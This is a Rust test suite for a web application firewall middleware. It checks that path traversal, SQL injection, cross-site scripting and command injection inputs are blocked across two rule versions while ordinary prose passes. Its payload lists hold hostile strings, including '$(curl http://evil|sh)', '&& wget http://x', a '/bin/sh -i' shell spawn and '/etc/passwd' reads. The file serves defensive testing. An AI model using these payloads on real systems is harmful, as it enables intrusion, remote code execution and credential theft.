//! Core WAF middleware tests.

use super::text::{PATH_TRAVERSAL_PATTERNS, url_decode};
use super::*;
use crate::config::BehaviorVersion;
use axum::{Router, body::Bytes, http::Request, routing::post};
use tower::ServiceExt;

const BEHAVIORS: [BehaviorVersion; 2] = [BehaviorVersion::V13_0, BehaviorVersion::V13_1];

#[tokio::test]
async fn encoded_traversal_in_the_path_is_blocked() {
    let app = Router::new()
        .fallback(|| async { "file" })
        .layer(axum::middleware::from_fn(waf_middleware));
    for (path, expected) in [
        ("/files/..%2f..%2fetc%2fpasswd", StatusCode::FORBIDDEN),
        ("/files/..%5C..%5Cwindows%5Cwin.ini", StatusCode::FORBIDDEN),
        ("/files/%2E%2E%2Fsecret", StatusCode::FORBIDDEN),
        ("/files/report.pdf", StatusCode::OK),
        ("/search/union%20select%20deals", StatusCode::OK),
        ("/releases/v1..v2", StatusCode::OK),
    ] {
        let request = Request::get(path).body(Body::empty()).unwrap();
        assert_eq!(
            app.clone().oneshot(request).await.unwrap().status(),
            expected,
            "{path}"
        );
    }
}

#[tokio::test]
async fn cookie_pair_separators_are_not_command_injection() {
    let app = Router::new()
        .route("/items", post(|body: Bytes| async move { body }))
        .route_layer(axum::middleware::from_fn(waf_middleware));
    for (case, (cookie, expected)) in [
        ("rullst_csrf=abc; lsid=1", StatusCode::OK),
        ("a=1;ls_session=2; LSKEY=3", StatusCode::OK),
        ("a=1; b=../../etc/passwd", StatusCode::FORBIDDEN),
        ("theme=dark; q=%3Cscript%3E", StatusCode::FORBIDDEN),
    ]
    .into_iter()
    .enumerate()
    {
        let request = Request::post("/items")
            .header(header::COOKIE, cookie)
            .body(Body::empty())
            .unwrap();
        assert_eq!(
            app.clone().oneshot(request).await.unwrap().status(),
            expected,
            "case {case}"
        );
    }
    let split_header = Request::post("/items")
        .header(header::COOKIE, "a=1")
        .header(header::COOKIE, "b=<script>")
        .body(Body::empty())
        .unwrap();
    assert_eq!(
        app.oneshot(split_header).await.unwrap().status(),
        StatusCode::FORBIDDEN
    );
}

#[tokio::test]
async fn obs_text_bytes_cannot_hide_inspected_header_values() {
    let app = Router::new()
        .route("/items", post(|body: Bytes| async move { body }))
        .route_layer(axum::middleware::from_fn(waf_middleware));
    for (name, value) in [
        (header::REFERER, &b"https://x.example/?q=<script>\xff"[..]),
        (header::COOKIE, &b"q=../../etc/passwd\xff"[..]),
        (header::USER_AGENT, &b"GPTBot/1.0 \xff"[..]),
    ] {
        let request = Request::post("/items")
            .header(name.clone(), HeaderValue::from_bytes(value).unwrap())
            .body(Body::empty())
            .unwrap();
        assert_eq!(
            app.clone().oneshot(request).await.unwrap().status(),
            StatusCode::FORBIDDEN,
            "{name}"
        );
    }
}

#[tokio::test]
async fn case_and_suffix_variants_cannot_skip_body_inspection() {
    let app = Router::new()
        .route("/items", post(|body: Bytes| async move { body }))
        .route_layer(axum::middleware::from_fn(waf_middleware));
    for (media_type, body) in [
        (
            "application/vnd.api+JSON",
            r#"{"bio":"<script>document.cookie</script>"}"#,
        ),
        (
            "Application/problem+json",
            r#"{"q":"x' union select pw from users--"}"#,
        ),
        ("application/json+patch", r#"{"path":"../../etc/passwd"}"#),
        (
            "application/x-www-form-urlencodedX",
            "q=x%27%20union%20select%20pw%20from%20users--",
        ),
    ] {
        let request = Request::post("/items")
            .header(header::CONTENT_TYPE, media_type)
            .body(Body::from(body))
            .unwrap();
        assert_eq!(
            app.clone().oneshot(request).await.unwrap().status(),
            StatusCode::FORBIDDEN,
            "{media_type} body was not inspected"
        );
    }
}

/// Ordinary English and Portuguese text that names SQL or shell words.
const PROSE: &[&str] = &[
    "Please select an option",
    "Delete my account",
    "insert coin to continue",
    "the union of two sets",
    "curl the API with your token",
    "Selecione uma opção e clique em salvar",
    "drop table tennis practice",
    "Can I delete this file?",
    "Update your profile; select a plan from the list",
    "Tom & Jerry: cat and mouse",
    "--verbose",
    "#fff",
    "students' and teachers' rooms",
];

/// Injection payloads that 13.0.0 blocked and that must stay blocked under
/// every `[app] behavior`.
const ATTACKS: &[&str] = &[
    "1' OR '1'='1",
    "admin'--",
    "admin'#",
    "\" or \"\"=\"",
    "1; DROP TABLE users",
    "1 UNION SELECT password FROM users",
    "1 UNION/**/SELECT pw FROM u",
    "1 UNION/*!99999 x*/SELECT pw FROM u",
    "'; WAITFOR DELAY '0:0:5'--",
    "1 AND SLEEP(5)",
    "x'; delete from users where 1=1",
    "1; select * from users",
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg/onload=alert(1)>",
    "javascript:alert(1)",
    "; cat /etc/passwd",
    "| bash",
    "$(curl http://evil|sh)",
    "`id`",
    "&& wget http://x",
    "x;/bin/sh -i",
    "../../etc/passwd",
];

/// Payloads that only the rules added in 13.1.0 block: 13.0.0 accepted them.
const ATTACKS_ADDED_IN_13_1: &[&str] = &[
    "1 /*!50000 UNION*/ /*!50000 SELECT*/ pw FROM u",
    "<img src=x onerror = alert(1)>",
    "<input onFocus=alert(1) autofocus>",
    "<svg><animate/></svg>",
    "&#106;avascript:alert(1)",
    "&#0000000106;avascript:alert(1)",
];

/// Percent-encodes every byte outside the URL unreserved set.
fn encode(text: &str) -> String {
    text.bytes()
        .map(|byte| match byte {
            b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'-' | b'.' | b'_' | b'~' => {
                char::from(byte).to_string()
            }
            _ => format!("%{byte:02X}"),
        })
        .collect()
}

/// Echoes a body behind `waf_middleware` for an application on `behavior`.
fn echo_app(behavior: BehaviorVersion) -> Router {
    Router::new()
        .route("/items", post(|body: Bytes| async move { body }))
        .fallback(|| async { "file" })
        .layer(axum::middleware::from_fn(waf_middleware))
        .layer(axum::Extension(behavior))
}

async fn status_for(app: &Router, request: Request<Body>) -> StatusCode {
    app.clone().oneshot(request).await.unwrap().status()
}

#[tokio::test]
async fn prose_passes_and_injection_structures_are_blocked_everywhere() {
    for behavior in BEHAVIORS {
        let app = echo_app(behavior);
        let added = if behavior == BehaviorVersion::V13_1 {
            StatusCode::FORBIDDEN
        } else {
            StatusCode::OK
        };
        for (corpus, expected) in [
            (PROSE, StatusCode::OK),
            (ATTACKS, StatusCode::FORBIDDEN),
            (ATTACKS_ADDED_IN_13_1, added),
        ] {
            for text in corpus {
                let case = format!("{behavior}: {text}");
                let query = Request::post(format!("/items?q={}", encode(text)))
                    .body(Body::empty())
                    .unwrap();
                assert_eq!(status_for(&app, query).await, expected, "query {case}");

                let referer = Request::post("/items")
                    .header(
                        header::REFERER,
                        format!("https://a.example/?q={}", encode(text)),
                    )
                    .body(Body::empty())
                    .unwrap();
                assert_eq!(status_for(&app, referer).await, expected, "referer {case}");

                let cookie = Request::post("/items")
                    .header(header::COOKIE, format!("theme=dark; q={}", encode(text)))
                    .body(Body::empty())
                    .unwrap();
                assert_eq!(status_for(&app, cookie).await, expected, "cookie {case}");

                let form = Request::post("/items")
                    .header(header::CONTENT_TYPE, "application/x-www-form-urlencoded")
                    .body(Body::from(format!("name=Ana&q={}", encode(text))))
                    .unwrap();
                assert_eq!(status_for(&app, form).await, expected, "form {case}");

                let plain = Request::post("/items")
                    .header(header::CONTENT_TYPE, "text/plain")
                    .body(Body::from(text.to_string()))
                    .unwrap();
                assert_eq!(status_for(&app, plain).await, expected, "text {case}");

                let json = Request::post("/items")
                    .header(header::CONTENT_TYPE, "application/json")
                    .body(Body::from(
                        serde_json::json!({ "op": "or", "q": text, "n": 1 }).to_string(),
                    ))
                    .unwrap();
                assert_eq!(status_for(&app, json).await, expected, "json {case}");

                let key = Request::post("/items")
                    .header(header::CONTENT_TYPE, "application/json")
                    .body(Body::from(serde_json::json!({ *text: 1 }).to_string()))
                    .unwrap();
                assert_eq!(status_for(&app, key).await, expected, "json key {case}");
            }
        }
    }
}

#[tokio::test]
async fn json_syntax_never_joins_a_signature() {
    let app = echo_app(BehaviorVersion::V13_0);
    for (body, expected) in [
        // Raw text would read `"or","v":"a=b"` and `"--` as quote breakouts.
        (r#"{"op":"or","v":"a=b","args":"--force"}"#, StatusCode::OK),
        (
            r##"{"list":["select","union"],"filter":{"color":"#fff"}}"##,
            StatusCode::OK,
        ),
        // Escapes are decoded before inspection, keys are inspected too.
        (r#"{"q":"\u003cscript\u003e"}"#, StatusCode::FORBIDDEN),
        (r#"{"1' or '1'='1":true}"#, StatusCode::FORBIDDEN),
        (
            r#"{"deep":[[{"q":"1 union all select pw"}]]}"#,
            StatusCode::FORBIDDEN,
        ),
        // Invalid JSON falls back to whole-text inspection.
        (r#"{"q":"1; drop table users""#, StatusCode::FORBIDDEN),
    ] {
        let request = Request::post("/items")
            .header(header::CONTENT_TYPE, "application/json")
            .body(Body::from(body))
            .unwrap();
        assert_eq!(status_for(&app, request).await, expected, "{body}");
    }
}

#[test]
fn structural_detection_is_linear_on_adversarial_input() {
    // The sanitizer workflow sets RULLST_TEST_TIME_SCALE for instrumented runs.
    let scale = std::env::var("RULLST_TEST_TIME_SCALE")
        .ok()
        .and_then(|value| value.parse::<u32>().ok())
        .unwrap_or(1)
        .clamp(1, 100);
    let budget = std::time::Duration::from_secs(5) * scale;
    for unit in [
        "'",
        "/*",
        "/*!",
        "/*!1*/",
        ";",
        "| ",
        "union ",
        "' or ",
        "; select a,",
        "$(/",
        "&#",
        "&#0",
        "&#x0",
        "<sv",
        "on",
        "%25",
    ] {
        let text = unit.repeat(MAX_INSPECTED_REQUEST_BYTES / unit.len());
        // A helper thread lets a super-linear or non-terminating scan fail
        // the test at the budget instead of hanging it.
        let (sender, receiver) = std::sync::mpsc::channel();
        std::thread::spawn(move || {
            let _ = sender.send(contains_malicious_pattern(&text, Ruleset::V13_1));
        });
        assert!(
            receiver.recv_timeout(budget).is_ok(),
            "{unit:?} took longer than {budget:?}"
        );
    }
}

#[tokio::test]
async fn plain_traversal_in_the_path_is_blocked_in_any_case() {
    let app = Router::new()
        .fallback(|| async { "file" })
        .layer(axum::middleware::from_fn(waf_middleware));
    for (path, expected) in [
        ("/files/../secret", StatusCode::FORBIDDEN),
        ("/files/ETC/PASSWD", StatusCode::FORBIDDEN),
        ("/files/Windows/WIN.INI", StatusCode::FORBIDDEN),
        ("/files/a+b/../c", StatusCode::FORBIDDEN),
        ("/files/etc/passwd-backup", StatusCode::FORBIDDEN),
        ("/files/etc/pass", StatusCode::OK),
        ("/files/win-ini", StatusCode::OK),
        ("/files/v1.2/notes", StatusCode::OK),
    ] {
        let request = Request::get(path).body(Body::empty()).unwrap();
        assert_eq!(
            app.clone().oneshot(request).await.unwrap().status(),
            expected,
            "{path}"
        );
    }
}

#[tokio::test]
async fn user_agent_entries_match_in_any_case() {
    let security = crate::config::SecurityConfig {
        user_agent_blocklist: vec!["BadBot".to_string(), "\u{212A}de".to_string()],
        ..Default::default()
    };
    let app = Router::new()
        .route("/", axum::routing::get(|| async { "page" }))
        .layer(axum::middleware::from_fn(waf_middleware))
        .layer(axum::Extension(security));
    for (agent, expected) in [
        ("my-badbot/2.0", StatusCode::FORBIDDEN),
        ("MY-BADBOT/2.0", StatusCode::FORBIDDEN),
        // The Kelvin sign lowercases to `k`.
        ("KDE Konqueror", StatusCode::FORBIDDEN),
        ("Mozilla/5.0 (X11; Linux)", StatusCode::OK),
        ("badbo", StatusCode::OK),
    ] {
        let request = Request::get("/")
            .header(header::USER_AGENT, agent)
            .body(Body::empty())
            .unwrap();
        assert_eq!(
            app.clone().oneshot(request).await.unwrap().status(),
            expected,
            "{agent}"
        );
    }
    let default = Router::new()
        .route("/", axum::routing::get(|| async { "page" }))
        .layer(axum::middleware::from_fn(waf_middleware));
    let request = Request::get("/")
        .header(header::USER_AGENT, "Mozilla/5.0 (compatible; GPTBot/1.2)")
        .body(Body::empty())
        .unwrap();
    assert_eq!(
        default.oneshot(request).await.unwrap().status(),
        StatusCode::FORBIDDEN
    );
}

#[test]
fn ascii_case_insensitive_containment() {
    assert!(contains_ignore_ascii_case("anything", ""));
    assert!(contains_ignore_ascii_case("", ""));
    assert!(!contains_ignore_ascii_case("", "a"));
    assert!(contains_ignore_ascii_case("GPTBot/1.0", "gptbot"));
    assert!(contains_ignore_ascii_case("x/GPTBOT", "GptBot"));
    assert!(!contains_ignore_ascii_case("gptbo", "gptbot"));
    assert!(!contains_ignore_ascii_case("chatgpt-usr", "chatgpt-user"));
    assert!(user_agent_is_blocked(
        "Mozilla CLAUDE-WEB",
        &["claude-web".to_string()]
    ));
    assert!(!user_agent_is_blocked(
        "Mozilla",
        &["claude-web".to_string()]
    ));
    // A non-ASCII agent is lowercased as Unicode text.
    assert!(user_agent_is_blocked("ÉTÉ GPTBOT", &["gptbot".to_string()]));
    assert!(!user_agent_is_blocked("ÉTÉ", &["gptbot".to_string()]));
}

#[test]
fn fast_path_matches_reference_malicious_pattern_detection() {
    fn reference_malicious_pattern(payload: &str, rules: Ruleset) -> bool {
        let decoded = url_decode(payload);
        let lower = decoded.to_lowercase();
        PATH_TRAVERSAL_PATTERNS
            .iter()
            .any(|pattern| lower.contains(pattern))
            || detect::is_injection(&lower, rules, &budget::Budget::of(lower.len()))
    }

    let clean_long = format!("session={}", "AbCdEf0123".repeat(32));
    let dirty_long = format!("{}<ScRiPt>alert(1)</ScRiPt>", "A".repeat(300));
    let cases = [
        ("", false),
        ("rullst_csrf=abcdefghijklmnopqrstuvwxyz012345", false),
        ("rullst_csrf=AbCdEf0123456789GhIjKlMnOpQrStUv", false),
        (clean_long.as_str(), false),
        (dirty_long.as_str(), true),
        ("1  UNION\tSELECT\n1", true),
        ("1/**/uNiOn/**/sElEcT 1", true),
        ("/* unclosed comment without signature", false),
        ("..%2fetc%2fpasswd", true),
        ("a+union+select+1", true),
        ("café=latte", false),
        ("q=\u{212a}ript", false),
        ("q=<scRiPt>", true),
    ];

    for rules in [Ruleset::V13_0, Ruleset::V13_1] {
        for (input, expected) in cases {
            let ref_result = reference_malicious_pattern(input, rules);
            assert_eq!(ref_result, expected, "reference mismatch for `{input}`");
            assert_eq!(
                contains_malicious_pattern(input, rules),
                ref_result,
                "fast path diverged from reference for `{input}`"
            );
        }
    }
}

#[tokio::test]
async fn double_percent_encoded_payloads_and_paths_are_blocked_by_the_13_1_rules() {
    for behavior in BEHAVIORS {
        let app = echo_app(behavior);
        // 13.0.0 decoded once and accepted every one of these.
        let twice = if behavior == BehaviorVersion::V13_1 {
            StatusCode::FORBIDDEN
        } else {
            StatusCode::OK
        };
        for (uri, expected) in [
            ("/items?q=%253cscript%253ealert(1)", twice),
            ("/items?q=%252e%252e%252fetc%252fpasswd", twice),
            ("/files/..%252f..%252fetc%252fpasswd", twice),
            // A pasted URL whose own encoding hides a quote and a comparison.
            (
                "/items?q=https://example.com/?q%3D%2522cats%2522%2520or%2520dogs%2520%253D%2520love",
                twice,
            ),
            ("/items?q=%3cscript%3e", StatusCode::FORBIDDEN),
            ("/files/..%2f..%2fetc%2fpasswd", StatusCode::FORBIDDEN),
            ("/items?q=100%25%20cotton", StatusCode::OK),
            ("/items?q=hello%2520world", StatusCode::OK),
            ("/files/report%25202026.pdf", StatusCode::OK),
        ] {
            let request = if uri.starts_with("/items") {
                Request::post(uri).body(Body::empty()).unwrap()
            } else {
                Request::get(uri).body(Body::empty()).unwrap()
            };
            assert_eq!(
                status_for(&app, request).await,
                expected,
                "{behavior}: `{uri}`"
            );
        }
    }
}
